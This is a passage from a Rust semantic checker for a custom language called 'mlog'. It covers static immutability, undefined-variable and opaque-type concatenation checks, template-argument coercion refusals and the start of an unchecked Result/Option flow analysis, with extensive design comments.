                        learnable_names,
                        errors,
                    );
                }
            }
        }
        Statement::IfThen {
            condition: cond,
            body,
            ..
        } => {
            check_expr_calls(
                cond,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for s in body {
                check_stmt_exprs(
                    s,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
            }
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_expr_calls(
                scrutinee,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for arm in arms {
                match arm {
                    MatchArm::Exact(_, body)
                    | MatchArm::StartsWith(_, body)
                    | MatchArm::Contains(_, body) => {
                        for s in body {
                            check_stmt_exprs(
                                s,
                                builtin_names,
                                pattern_param_counts,
                                learnable_names,
                                errors,
                            );
                        }
                    }
                    MatchArm::Compare(_, expr, body) => {
                        check_expr_calls(
                            expr,
                            builtin_names,
                            pattern_param_counts,
                            learnable_names,
                            errors,
                        );
                        for s in body {
                            check_stmt_exprs(
                                s,
                                builtin_names,
                                pattern_param_counts,
                                learnable_names,
                                errors,
                            );
                        }
                    }
                }
            }
            if let Some(else_body) = else_body {
                for s in else_body {
                    check_stmt_exprs(
                        s,
                        builtin_names,
                        pattern_param_counts,
                        learnable_names,
                        errors,
                    );
                }
            }
        }
        Statement::Break | Statement::Continue => {}
        // Наряд №266: memory statements' expressions go through the same
        // call/arity/undefined-function checks as every other statement.
        Statement::Memorize(m) => {
            check_expr_calls(
                &m.value,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::Forget(f) => {
            check_expr_calls(
                &f.query,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::Relate(r) => {
            check_expr_calls(
                &r.from,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            check_expr_calls(
                &r.to,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
    }
}

// ── Наряд №264: static immutability enforcement ─────────────────────
//
// Contract (№14, REFERENCE.md §3.2, examples/p30_assign_*): a variable is
// immutable unless bound with `let mut`; assignment to an immutable
// variable is an error "cannot assign to immutable variable: x (use
// 'let mut x' to make it mutable)". Until this pass the contract lived
// ONLY in the tree-walking interpreter's runtime (execution.rs
// eval_statements_cf) — `mlog check` passed violating programs and the
// VM compiled them silently.
//
// The walk mirrors TW's EXACT mutability model so `mlog check` never
// diverges from `mlog run`:
//   - a flat `HashSet<String>` of mutable names is threaded through ALL
//     nested blocks and never popped (execution.rs:946 passes the same
//     `mutable_vars` down into if/while/each/match bodies — a `let mut`
//     inside a block stays in effect for the rest of the function);
//   - pattern params are NOT mutable (they never enter mutable_vars);
//   - `each` / `each i, item` loop variables are NOT mutable (they are
//     env.insert-ed per iteration, never added to mutable_vars);
//   - the mutability check happens BEFORE the variable is resolved, so an
//     assignment to a never-declared name reports the same immutability
//     message (TW behavior, execution.rs:989-992) — not a separate
//     "undefined variable" diagnostic.

/// The error text is the TW лекало verbatim (execution.rs:991) —
/// examples/p30_assign_immutable.error is matched against the TW channel
/// and must keep matching whichever backend surfaces the contract.
pub(crate) fn immutability_error_text(name: &str) -> String {
    format!(
        "cannot assign to immutable variable: {} (use 'let mut {}' to make it mutable)",
        name, name
    )
}

/// Entry point: check one statement list (pattern body / route body) with
/// an initially-empty mutable set (params are immutable; route bodies have
/// no params at all).
fn check_pattern_mutability(body: &[Statement], errors: &mut Vec<SpannedError>) {
    let mut mutable: HashSet<String> = HashSet::new();
    check_stmts_mutability(body, &mut mutable, errors);
}

fn check_stmts_mutability(
    stmts: &[Statement],
    mutable: &mut HashSet<String>,
    errors: &mut Vec<SpannedError>,
) {
    for stmt in stmts {
        check_stmt_mutability(stmt, mutable, errors);
    }
}

fn check_stmt_mutability(
    stmt: &Statement,
    mutable: &mut HashSet<String>,
    errors: &mut Vec<SpannedError>,
) {
    match stmt {
        Statement::LetBinding {
            name,
            mutable: is_mut,
            ..
        } => {
            // `let` (mutable or not) rebinds the name in the flat env;
            // only `let mut` makes it assignable. TW: execution.rs:977-988.
            if *is_mut {
                mutable.insert(name.clone());
            }
        }
        Statement::Assign { name, span, .. } => {
            if !mutable.contains(name) {
                errors.push(SpannedError::at(
                    immutability_error_text(name),
                    span.clone(),
                ));
            }
            // The assigned value expression is walked by check_stmt_exprs.
        }
        // Recurse into every nested block with the SAME set — flat
        // function-level model, mirrors eval_statements_cf exactly.
        Statement::Each { body, .. } => check_stmts_mutability(body, mutable, errors),
        Statement::EachWithIndex { body, .. } => check_stmts_mutability(body, mutable, errors),
        Statement::While { body, .. } => check_stmts_mutability(body, mutable, errors),
        Statement::IfThen { body, .. } => check_stmts_mutability(body, mutable, errors),
        Statement::IfElseBlock {
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_stmts_mutability(then_body, mutable, errors);
            for (_, body) in else_ifs {
                check_stmts_mutability(body, mutable, errors);
            }
            if let Some(else_body) = else_body {
                check_stmts_mutability(else_body, mutable, errors);
            }
        }
        Statement::Match {
            arms, else_body, ..
        } => {
            for arm in arms {
                match arm {
                    MatchArm::Exact(_, body)
                    | MatchArm::StartsWith(_, body)
                    | MatchArm::Contains(_, body) => {
                        check_stmts_mutability(body, mutable, errors);
                    }
                    MatchArm::Compare(_, _, body) => {
                        check_stmts_mutability(body, mutable, errors);
                    }
                }
            }
            if let Some(else_body) = else_body {
                check_stmts_mutability(else_body, mutable, errors);
            }
        }
        Statement::Return { .. } | Statement::ExprStmt { .. } => {}
        // Наряд №266: memory statements never assign to variables — no
        // mutability implications.
        Statement::Memorize(_) | Statement::Forget(_) | Statement::Relate(_) => {}
        Statement::Break | Statement::Continue => {}
    }
}

// ── №617 (ledger gh#967 §3): the variable-scope walk + the static opaque-concat check ─────────────
//
// Three ledger-§3 tests (tests/phase19_22_constraints.rs) hung #[ignore]:
// (1) an opaque-typed operand in a `+` concat was refused only at RUNTIME
// (execution.rs eval_binop — "cannot concatenate opaque type …"), never at
// check time; (2) a read of an undefined variable passed `mlog check` and
// exploded at runtime; (3) an assignment to an undefined variable passed
// check silently (the №264 immutability pass resolves only `let mut`
// facts — it deliberately reports the immutability message for a
// never-declared name, the TW runtime behavior — it does NOT decide
// definedness). This pass closes all three, backend-agnostic (AST-level):
// the run/serve startup gate refuses on BOTH backends before any backend
// compiles anything.
//
// The scope model is the TW env model EXACTLY (eval_statements_cf):
//   - ONE flat set of bound names threaded through ALL nested blocks and
//     NEVER popped (execution.rs threads the same `env` into every block;
//     a `let` inside a branch stays visible for the rest of the body);
//   - pattern params are pre-bound; ROUTE bodies have no params (the TW
//     route env starts empty, server.rs:2587);
//   - entity declarations resolve as GLOBALS on every Ident read
//     (execution.rs: `env.get(name).or_else(self.variables.get(name))`)
//     — the map is built over the whole declaration list regardless of
//     source order;
//   - `each x in …` / `each i, item in …` loop variables bind like `let`
//     (env.insert per iteration, never popped);
//   - a LetBinding re-binds (shadows) the name — any inherited opaque
//     fact is replaced (env.insert semantics).
//
// The opaque facts tracked statically are the DECLARED ones only: entity
// type annotations (coerced by №114 at runtime), pattern param type
// annotations (resolved through the №119 alias map), and the let-chain
// (a binding whose initializer is a bare Ident of an opaque binding).
// Builtins returning opaque VALUES (escape_html → Html, query() → Query)
// are NOT inferred here — the registry's stage-0 Type carries opaque
// FAMILIES, not the concrete runtime type names the runtime guard
// prints; inventing a name would stamp an honest gap. The runtime guard
// stays the complete backstop (fail-closed) — this pass shifts the
// declared-fact class LEFT, it does not claim the whole class.
//
// Known honest divergence (loud, per the naryad's boundary rule): an
// assignment to a NEVER-declared name reports
// "assignment to undefined variable: n" at CHECK time (the ledger §3
// contract) while the TW runtime reports the №264 immutability message
// for the same program (the mutability check precedes resolution there —
// execution.rs:989-992). Both refuse fail-closed; the static diagnostic
// fires first and names the actual defect.

/// The flat variable scope threaded through one body (the TW env лекало).
struct VarScope {
    /// Every name a bare `Ident` may legally read.
    bound: HashSet<String>,
    /// №617: name → the DECLARED opaque type name (Html/Secret/…) — the
    /// static fact the opaque-concat check refuses on.
    opaque: HashMap<String, String>,
    /// №662 (ADR-0188 (б)): the program's template names (the №250
    /// registration set, collected from the checked AST declarations) —
    /// the unknown-template refusal reads it. Cloned at the body entry
    /// (once per body — the sets are small); no lifetime threading
    /// through the 55-site walk.
    templates: HashSet<String>,
    /// №662 (ADR-0188 (б)): pattern name → the RESOLVED param type names
    /// (the argument-position coercion rule reads it).
    pattern_param_types: HashMap<String, Vec<String>>,
    /// №685 (gh#1252, В44): template name → the RESOLVED positional param
    /// type names — the render() argument-position coercion rule (the
    /// №662 rule-1 twin for templates) reads it.
    template_param_types: HashMap<String, Vec<String>>,
}

/// Entry point for PATTERN bodies: params pre-bound, ALL entities as
/// globals (both kinds — the runtime resolves any entity name), the
/// opaque map carries only the opaque-typed subset.
#[allow(clippy::too_many_arguments)]
fn check_pattern_variables(
    body: &[Statement],
    params: &[crate::ast::Param],
    type_alias_map: &HashMap<String, String>,
    entity_opaque: &HashMap<String, String>,
    entity_names: &HashSet<String>,
    templates: &HashSet<String>,
    template_param_types: &HashMap<String, Vec<String>>,
    pattern_param_types: &HashMap<String, Vec<String>>,
    errors: &mut Vec<SpannedError>,
) {
    let mut scope = VarScope {
        bound: HashSet::new(),
        opaque: HashMap::new(),
        templates: templates.clone(),
        template_param_types: template_param_types.clone(),
        pattern_param_types: pattern_param_types.clone(),
    };
    for p in params {
        scope.bound.insert(p.name.clone());
        let resolved = type_alias_map
            .get(&p.type_name)
            .map(|s| s.as_str())
            .unwrap_or(&p.type_name);
        if crate::ast::is_opaque_type(resolved) {
            scope.opaque.insert(p.name.clone(), resolved.to_string());
        }
    }
    for name in entity_names {
        scope.bound.insert(name.clone());
    }
    for (name, ty) in entity_opaque {
        scope.opaque.insert(name.clone(), ty.clone());
    }
    check_stmts_vars(body, &mut scope, errors);
}

/// Entry point for ROUTE bodies: no params (the TW route env starts
/// empty — server.rs:2587), entities resolve as globals.
fn check_body_variables(
    body: &[Statement],
    entity_opaque: &HashMap<String, String>,
    entity_names: &HashSet<String>,
    templates: &HashSet<String>,
    template_param_types: &HashMap<String, Vec<String>>,
    pattern_param_types: &HashMap<String, Vec<String>>,
    errors: &mut Vec<SpannedError>,
) {
    let mut scope = VarScope {
        bound: HashSet::new(),
        opaque: HashMap::new(),
        templates: templates.clone(),
        template_param_types: template_param_types.clone(),
        pattern_param_types: pattern_param_types.clone(),
    };
    for name in entity_names {
        scope.bound.insert(name.clone());
    }
    for (name, ty) in entity_opaque {
        scope.opaque.insert(name.clone(), ty.clone());
    }
    check_stmts_vars(body, &mut scope, errors);
}

/// №662 (ADR-0188 option (б), rule 1): the String-SHAPED value — a
/// literal or a `+` chain (the concat shape the injection rides). The
/// deeper inference (an Ident of a String-typed binding, a call's return
/// type) stays out — the same depth limit the №617 walk documents.
fn expr_is_string_shaped(expr: &Expr) -> bool {
    // №510 posture: no wildcard — every Expr variant is named, a new
    // variant forces this list to grow consciously.
    match expr {
        Expr::StringLit { .. } => true,
        Expr::BinaryOp {
            op: crate::ast::BinOp::Add,
            ..
        } => true,
        Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. }
        | Expr::FieldAccess { .. }
        | Expr::FnCall { .. }
        | Expr::QualifiedCall { .. }
        | Expr::BinaryOp { .. }
        | Expr::IfElse { .. }
        | Expr::List { .. }
        | Expr::IndexAccess { .. }
        | Expr::StructLit { .. }
        | Expr::BlockIfElse { .. }
        | Expr::MatchExpr { .. }
        | Expr::Try { .. }
        | Expr::HandleSource { .. }
        | Expr::ProvBind { .. } => false,
    }
}

fn check_stmts_vars(stmts: &[Statement], scope: &mut VarScope, errors: &mut Vec<SpannedError>) {
    for stmt in stmts {
        check_stmt_vars(stmt, scope, errors);
    }
}

fn check_stmt_vars(stmt: &Statement, scope: &mut VarScope, errors: &mut Vec<SpannedError>) {
    match stmt {
        Statement::LetBinding { name, value, .. } => {
            check_expr_vars(value, scope, errors);
            // The binding overwrites any inherited fact (env.insert — the
            // flat shadowing semantics of the runtime).
            scope.opaque.remove(name);
            // The honest static opaque facts for the new binding: a bare
            // Ident of an opaque binding (the let-chain; deeper inference
            // stays out — see the module comment).
            if let Expr::Ident { name: src, .. } = value {
                if let Some(t) = scope.opaque.get(src) {
                    let t = t.clone();
                    scope.opaque.insert(name.clone(), t);
                }
            }
            scope.bound.insert(name.clone());
        }
        Statement::Assign {
            name, value, span, ..
        } => {
            check_expr_vars(value, scope, errors);
            if !scope.bound.contains(name) {
                // The ledger §3 contract: the assignment target must be
                // bound. (The TW runtime reports the №264 immutability
                // message for this shape — the divergence is documented
                // and loud, both refusals are fail-closed.)
                errors.push(
                    SpannedError::at(
                        format!("assignment to undefined variable: {}", name),
                        span.clone(),
                    )
                    .with_kind(SemanticErrorKind::UndefinedVariable),
                );
            }
            // The value expression is walked by check_expr_vars above.
        }
        Statement::Return { value: expr, .. } | Statement::ExprStmt { expr, .. } => {
            check_expr_vars(expr, scope, errors);
        }
        Statement::Each {
            variable,
            iterable,
            body,
            ..
        } => {
            check_expr_vars(iterable, scope, errors);
            scope.bound.insert(variable.clone());
            scope.opaque.remove(variable);
            check_stmts_vars(body, scope, errors);
        }
        Statement::EachWithIndex {
            index_var,
            item_var,
            iterable,
            body,
            ..
        } => {
            check_expr_vars(iterable, scope, errors);
            scope.bound.insert(index_var.clone());
            scope.bound.insert(item_var.clone());
            scope.opaque.remove(index_var);
            scope.opaque.remove(item_var);
            check_stmts_vars(body, scope, errors);
        }
        Statement::While {
            condition, body, ..
        } => {
            check_expr_vars(condition, scope, errors);
            check_stmts_vars(body, scope, errors);
        }
        Statement::IfThen {
            condition, body, ..
        } => {
            check_expr_vars(condition, scope, errors);
            check_stmts_vars(body, scope, errors);
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_expr_vars(condition, scope, errors);
            check_stmts_vars(then_body, scope, errors);
            for (cond, body) in else_ifs {
                check_expr_vars(cond, scope, errors);
                check_stmts_vars(body, scope, errors);
            }
            if let Some(else_body) = else_body {
                check_stmts_vars(else_body, scope, errors);
            }
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_expr_vars(scrutinee, scope, errors);
            for arm in arms {
                match arm {
                    MatchArm::Exact(_, body)
                    | MatchArm::StartsWith(_, body)
                    | MatchArm::Contains(_, body) => {
                        check_stmts_vars(body, scope, errors);
                    }
                    MatchArm::Compare(_, expr, body) => {
                        check_expr_vars(expr, scope, errors);
                        check_stmts_vars(body, scope, errors);
                    }
                }
            }
            if let Some(else_body) = else_body {
                check_stmts_vars(else_body, scope, errors);
            }
        }
        Statement::Memorize(m) => check_expr_vars(&m.value, scope, errors),
        Statement::Forget(f) => check_expr_vars(&f.query, scope, errors),
        Statement::Relate(r) => {
            check_expr_vars(&r.from, scope, errors);
            check_expr_vars(&r.to, scope, errors);
        }
        Statement::Break | Statement::Continue => {}
    }
}

/// The NAME-REFERENCE argument positions (№617): the runtime treats a
/// bare `Ident` in these slots as a compile-time reference to a
/// top-level declaration — NEVER a variable read (execution.rs: render
/// №115 pushes the template name as a String; reflex_train/predict/
/// save/metrics/generate №179b/№180/№187/№193 resolve the model name
/// via reflex_names → Value::Reflex). The variable walk skips exactly
/// these slots; an undeclared reference is the runtime's own loud error
/// ("model 'X' not declared"), unchanged.
fn is_name_reference_builtin(name: &str) -> bool {
    matches!(
        name,
        "render"
            | crate::reflex_ops::NAME_REFLEX_TRAIN
            | crate::reflex_ops::NAME_REFLEX_PREDICT
            | crate::reflex_ops::NAME_REFLEX_SAVE
            | crate::reflex_ops::NAME_REFLEX_METRICS
            | crate::reflex_ops::NAME_REFLEX_GENERATE
            // №825 (ADR-0200): attest_verify(Model) — the same bare-Ident
            // name-reference form (the reflex-group marshaling shape; the
            // runtime resolves the model through reflex_names → Value::Reflex).
            | crate::builtins::NAME_ATTEST_VERIFY
    )
}

/// The reserved expression/statement keywords (№617): a bare `Ident`
/// node carrying one of these names is a PARSE ARTIFACT of the tolerated
/// legacy shapes (the self-host parser's `while if … {` / dangling-`else`
/// chains — self-host/parser.mlog), never a user variable reference: the
/// grammar reserves the words, so no legal program reads a variable
/// spelled `if`/`then`/… and the runtime never evaluates the artifact
/// nodes (parser.mlog runs green on main — the naryad_197 evidence).
/// The variable walk skips exactly these names; a REAL undefined
/// variable is never spelled with a reserved word, so the exemption
/// cannot mask the ledger §3 defect class. The artifact itself (the
/// expression parser accepting stray keyword tokens as bare Idents) is
/// a separate parser finding — recorded in the PR, not silently
/// swallowed here.
fn is_reserved_keyword(name: &str) -> bool {
    matches!(
        name,
        "if" | "then"
            | "else"
            | "while"
            | "each"
            | "in"
            | "match"
            | "return"
            | "let"
            | "mut"
            | "break"
            | "continue"
            | "true"
            | "false"
            | "and"
            | "or"
            | "not"
            | "try"
    )
}

fn check_expr_vars(expr: &Expr, scope: &mut VarScope, errors: &mut Vec<SpannedError>) {
    match expr {
        Expr::Ident { name, span } => {
            // №617: the keyword-ident exemption — see is_reserved_keyword.
            if is_reserved_keyword(name) {
                return;
            }
            if !scope.bound.contains(name) {
                // The TW runtime message verbatim (execution.rs), the
                // runtime's stable №479 code attached — the static refusal
                // and the runtime refusal share one class signature.
                errors.push(
                    SpannedError::at(format!("undefined variable: {}", name), span.clone())
                        .with_kind(SemanticErrorKind::UndefinedVariable),
                );
            }
        }
        Expr::FieldAccess { object, .. } => check_expr_vars(object, scope, errors),
        Expr::FnCall { name, args, span } => {
            // №662 (ADR-0188 option (б), rule 2): the unknown-template
            // refusal — a `render("Name", …)` whose statically-resolvable
            // name (a literal, or a bare Ident — the name-reference slot)
            // is absent from the collected template declarations. The
            // runtime message is mirrored verbatim (http.rs builtin_render);
            // a dynamic expr name stays the runtime's backstop.
            if name == "render" {
                if let Some(first) = args.first() {
                    // №510 posture: no wildcard — every Expr variant is
                    // named. ONLY a String literal is statically resolvable:
                    // a bare Ident is a RUNTIME-evaluated name (the leak
                    // suite's render(raw) passes the variable holding the
                    // name — the CI-verified false positive №662 fixed) —
                    // every non-literal form stays the runtime's backstop.
                    let wanted = match first {
                        Expr::StringLit { value, .. } => Some(value.clone()),
                        // a bare Ident = a RUNTIME-evaluated name (the
                        // ok_448 leak-flow shape) — the backstop, never a
                        // static refusal
                        Expr::Ident { .. } => None,
                        Expr::FloatLit { .. }
                        | Expr::BoolLit { .. }
                        | Expr::FieldAccess { .. }
                        | Expr::FnCall { .. }
                        | Expr::QualifiedCall { .. }
                        | Expr::BinaryOp { .. }
                        | Expr::IfElse { .. }
                        | Expr::List { .. }
                        | Expr::IndexAccess { .. }
                        | Expr::StructLit { .. }
                        | Expr::BlockIfElse { .. }
                        | Expr::MatchExpr { .. }
                        | Expr::Try { .. }
                        | Expr::HandleSource { .. }
                        | Expr::ProvBind { .. } => None,
                    };
                    if let Some(wanted) = wanted {
                        if !scope.templates.contains(&wanted) {
                            errors.push(
                                SpannedError::at(
                                    format!(
                                        "render(): unknown template '{}' — declare it with `template {}(...) -> Html {{ ... }}`",
                                        wanted, wanted
                                    ),
                                    span.clone(),
                                )
                                .with_kind(SemanticErrorKind::UnknownTemplate),
                            );
                        }
                        // №685 (gh#1252, В44): the argument-position
                        // coercion rule for render() — the №662 rule-1
                        // twin for templates. A String-SHAPED argument
                        // flowing into an Html-typed parameter (positional,
                        // args[1..] ↔ params) is the implicit coercion the
                        // runtime accepts silently (builtin_render takes
                        // Value::String for any param) — the exact hole the
                        // S-1 scenario rode for a raw parameter. The static
                        // refusal names the explicit producer; the runtime
                        // stays the backstop.
                        if let Some(param_types) = scope.template_param_types.get(&wanted) {
                            for (i, arg) in args.iter().skip(1).enumerate() {
                                if let Some(pt) = param_types.get(i) {
                                    if pt == "Html" && expr_is_string_shaped(arg) {
                                        errors.push(
                                            SpannedError::at(
                                                format!(
                                                    "implicit String→Html coercion in argument {} of render('{}') — build the value with an explicit Html producer (render)",
                                                    i + 1,
                                                    wanted
                                                ),
                                                arg.span().clone(),
                                            )
                                            .with_kind(SemanticErrorKind::ImplicitOpaqueCoercion),
                                        );
                                    }
                                }
                            }
                        }
                    }
                }
            }
            // №662 (ADR-0188 option (б), rule 1, the ARGUMENT position):
            // a String-shaped argument flowing into a pattern param
            // declared with an opaque type — the implicit coercion the
            // runtime accepted silently (№114).
            if let Some(param_types) = scope.pattern_param_types.get(name) {
                for (i, arg) in args.iter().enumerate() {
                    if let Some(pt) = param_types.get(i) {
                        if crate::ast::is_opaque_type(pt) && expr_is_string_shaped(arg) {
                            errors.push(
                                SpannedError::at(
                                    format!(
                                        "implicit String→{} coercion in argument {} of {} — build the value with an explicit {} producer (render)",
                                        pt,
                                        i + 1,
                                        name,
                                        pt
                                    ),
                                    arg.span().clone(),
                                )
                                .with_kind(SemanticErrorKind::ImplicitOpaqueCoercion),
                            );
                        }
                    }
                }
            }
            for (i, arg) in args.iter().enumerate() {
                // №617: the name-reference slots (render/reflex_*) — a bare
                // Ident there is a declaration reference, not a variable.
                if i == 0 && is_name_reference_builtin(name) {
                    continue;
                }
                check_expr_vars(arg, scope, errors);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for arg in args {
                check_expr_vars(arg, scope, errors);
            }
        }
        Expr::BinaryOp {
            left, op, right, ..
        } => {
            // №617: the static twin of the runtime concat guard —
            // execution.rs eval_binop refuses Add on an opaque VALUE with
            // this exact message. The static check fires on the DECLARED
            // opaque fact before the program runs.
            if matches!(op, crate::ast::BinOp::Add) {
                for side in [left, right] {
                    if let Expr::Ident { name, span } = side.as_ref() {
                        if let Some(t) = scope.opaque.get(name) {
                            errors.push(
                                SpannedError::at(
                                    format!("cannot concatenate opaque type {}", t),
                                    span.clone(),
                                )
                                .with_kind(SemanticErrorKind::OpaqueConcat),
                            );
                        }
                    }
                }
            }
            check_expr_vars(left, scope, errors);
            check_expr_vars(right, scope, errors);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_expr_vars(condition, scope, errors);
            check_expr_vars(then_branch, scope, errors);
            check_expr_vars(else_branch, scope, errors);
        }
        Expr::List { items, .. } => {
            for item in items {
                check_expr_vars(item, scope, errors);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            check_expr_vars(object, scope, errors);
            check_expr_vars(index, scope, errors);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_expr_vars(v, scope, errors);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_expr_vars(condition, scope, errors);
            check_stmts_vars(then_body, scope, errors);
            for (cond, body) in else_ifs {
                check_expr_vars(cond, scope, errors);
                check_stmts_vars(body, scope, errors);
            }
            if let Some(else_body) = else_body {
                check_stmts_vars(else_body, scope, errors);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_expr_vars(scrutinee, scope, errors);
            for arm in arms {
                match arm {
                    MatchArm::Exact(_, body)
                    | MatchArm::StartsWith(_, body)
                    | MatchArm::Contains(_, body) => {
                        check_stmts_vars(body, scope, errors);
                    }
                    MatchArm::Compare(_, expr, body) => {
                        check_expr_vars(expr, scope, errors);
                        check_stmts_vars(body, scope, errors);
                    }
                }
            }
            if let Some(else_body) = else_body {
                check_stmts_vars(else_body, scope, errors);
            }
        }
        Expr::Try { expr: inner, .. } => check_expr_vars(inner, scope, errors),
        Expr::ProvBind { inner, .. } => check_expr_vars(inner, scope, errors),
        // Literals carry no idents; HandleSource's `origin` names a
        // declared origin (the ADR-0164 rule), not a variable.
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::HandleSource { .. } => {}
    }
}

// ── №802 (gh#1549, волна 65, P2 — the C6 R-b 2 static check) ─────────
//
// ADR-0198 (№792) accepted the error model: `Result<T>` is the type of
// the `try` result (`Struct{ok, value, error}`, ADR-0142), `Option<T>`
// is the spelling of `T|Unit` — the ALIASES of the existing shapes.
// Nothing stopped a program from reading `r.value` without ever
// checking `r.ok`, or from using a `T|Unit` value where `T` is
// required — the failure surfaced only at RUNTIME. This pass shifts
// BOTH refusals left to the shared semantic pass (backend-independent
// by construction — the №673 contour shape): every `mlog check`, the
// №523 run gate and the serve/mcp-serve startup gates refuse the
// class on BOTH backends.
//
// The shape (the registry-task wording, verbatim):
//   1. the flow-sensitive check: `.value` on a try-result outside a
//      branch where `.ok` was proven — [UNCHECKED_RESULT]; a `T|Unit`
//      value used in a `T` position without the Unit handling —
//      [UNCHECKED_OPTION];
//   2. CONSERVATIVE: when the guard cannot be proven, the error fires,
//      and the explicit suppression comment
//      `// allow(unchecked_result): <reason>` (visible at review)
//      is the sanctioned escape — a BARE allow (no reason) is NOT a
//      suppression (the honest-spelling rule, pinned);
//   3. the Result-ness comes ONLY from the `try` binding (a row
//      struct's `.value` field never fires — the p7-compat negative).
//
// The guard grammar the walker PROVES (everything else is
// "unsure" → error → suppress):
//   - `if r.ok { ... }` — the then-branch is checked;
//   - `if r.ok == true` / `true == r.ok` — the then-branch;
//   - `if r.ok == false { return ... }` — the code AFTER the if is
//     checked (the early-exit dominance; a top-level return/break/
//     continue in the branch proves the exit);
//   - `if not(r.ok) { return ... }` — the same dominance form;
//   - `A and B` — the right side is walked under A's then-facts
//     (`and` short-circuits on BOTH backends — the execution.rs fact);
//   - `match r.ok { "true" then { ... } }` — the "true" arm is checked;
//   - `if type_of(v) == "Unit" { return ... }` — after the if the
//     Unit arm is excluded; `type_of(v) != "Unit"` — the then-branch.
// The Option T-positions the walker refuses: the arithmetic/ordering
// binary operands (Add/Sub/Mul/Div/Gt/Lt/Ge/Le), the `each` iterable,
// the string-key index access, and the declared-pattern arguments
// whose parameter spelling is a precise (non-union, non-Fluid) type.
// `to_string` is the sanctioned total projection — never a T position.
// The builtin ARGUMENT positions carry no param types in the registry
// (the №467 stage-0 SSOT records only the returns) — that lane stays
// out of this naryad's refusal surface, honestly (recorded in the
// report; widening it is a registry decision, not a walker guess).

/// №802: the stable code of the unchecked try-result read.
pub const CODE_UNCHECKED_RESULT: &str = "UNCHECKED_RESULT";

/// №802: the stable code of the unchecked `T|Unit` use.
pub const CODE_UNCHECKED_OPTION: &str = "UNCHECKED_OPTION";

/// The declared surface of the plain-name callables: the RAW return
/// spelling (the union arms live in the string — the №740 erasure
/// keeps `Type::Union` a flat tag) and the RAW parameter spellings.
struct UncheckedCallables {
    returns_raw: std::collections::HashMap<String, String>,
    params_raw: std::collections::HashMap<String, Vec<String>>,
}

#[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the collect maps only the plain-name callables' declared surfaces (pattern/learnable); every other declaration contributes no callable — a future callable-bearing declaration joins this match at the next audit
impl UncheckedCallables {
    fn collect(declarations: &[Declaration]) -> Self {
        let mut map = Self {
            returns_raw: std::collections::HashMap::new(),
            params_raw: std::collections::HashMap::new(),
        };
        for d in declarations {
            match d {
                Declaration::Pattern(p) => {
                    map.returns_raw
                        .insert(p.name.clone(), p.return_type.clone());
                    map.params_raw.insert(
                        p.name.clone(),
                        p.params.iter().map(|q| q.type_name.clone()).collect(),
                    );
                }
                Declaration::LearnablePattern(l) => {
                    map.returns_raw
                        .insert(l.name.clone(), l.return_type.clone());
                    map.params_raw.insert(
                        l.name.clone(),
                        l.params.iter().map(|q| q.type_name.clone()).collect(),
                    );
                }
                _ => {}
            }
        }
        map
    }
}

/// The TOP-LEVEL arms of a union spelling — the `|` split that respects
/// the angle-bracket nesting (`List<Float|String|Unit>` has ONE
/// top-level arm, the List head; its inner unions are element facts,
/// not the variable's shape).
fn union_arms_top(raw: &str) -> Vec<String> {
    let mut arms = Vec::new();
    let mut depth = 0usize;
    let mut cur = String::new();
    for ch in raw.chars() {
        match ch {
            '<' => {
                depth += 1;
                cur.push(ch);
            }
            '>' => {
                depth = depth.saturating_sub(1);
                cur.push(ch);
            }
            '|' if depth == 0 => {
                arms.push(cur.trim().to_string());
                cur.clear();
            }
            _ => cur.push(ch),
        }
    }
    arms.push(cur.trim().to_string());
    arms
}

/// The ADR-0198 Option shape: a MULTI-ARM union whose top-level arms
/// include `Unit`. A bare `Unit` return is not an Option (nothing to
/// unwrap); a parameterized `List<...|Unit>` is not a top-level Option.
fn raw_is_option(raw: &str) -> bool {
    let arms = union_arms_top(raw);
    arms.len() > 1 && arms.iter().any(|a| a.eq_ignore_ascii_case("Unit"))
}

/// Whether the builtin's registry row returns an Option shape (the
/// `return_type_raw` SSOT — the same literal `from_path` consumed).
fn builtin_returns_option(name: &str) -> bool {
    crate::builtins::BUILTIN_REGISTRY
        .iter()
        .find(|s| s.name == name)
        .map(|s| raw_is_option(s.return_type_raw))
        .unwrap_or(false)
}

/// The flow state of one straight-line block.
#[derive(Clone, Default)]
struct UncheckedFlow {
    /// var → the `.ok` guard proven? (present = bound to a try result)
    try_vars: std::collections::HashMap<String, bool>,
    /// var → the Unit arm excluded? (present = bound to an Option shape)
    opt_vars: std::collections::HashMap<String, bool>,
}

/// The guard facts one condition proves for the branches of its `if`.
#[derive(Default, Clone)]
struct GuardFacts {
    try_then: Vec<String>,
    try_else: Vec<String>,
    opt_then: Vec<String>,
    opt_else: Vec<String>,
    /// The then-branch proves the NEGATED side (`not(r.ok)`,
    /// `r.ok == false`, `type_of(v) == "Unit"`) — a top-level early exit
    /// there makes the code AFTER the if carry the else-facts.
    negated: bool,
}

impl GuardFacts {
    fn is_empty(&self) -> bool {
        self.try_then.is_empty()
            && self.try_else.is_empty()
            && self.opt_then.is_empty()
            && self.opt_else.is_empty()
    }
}

/// Mark the tracked variables the names name (an untracked name's
/// guard is a no-op — the honesty of the narrow surface).
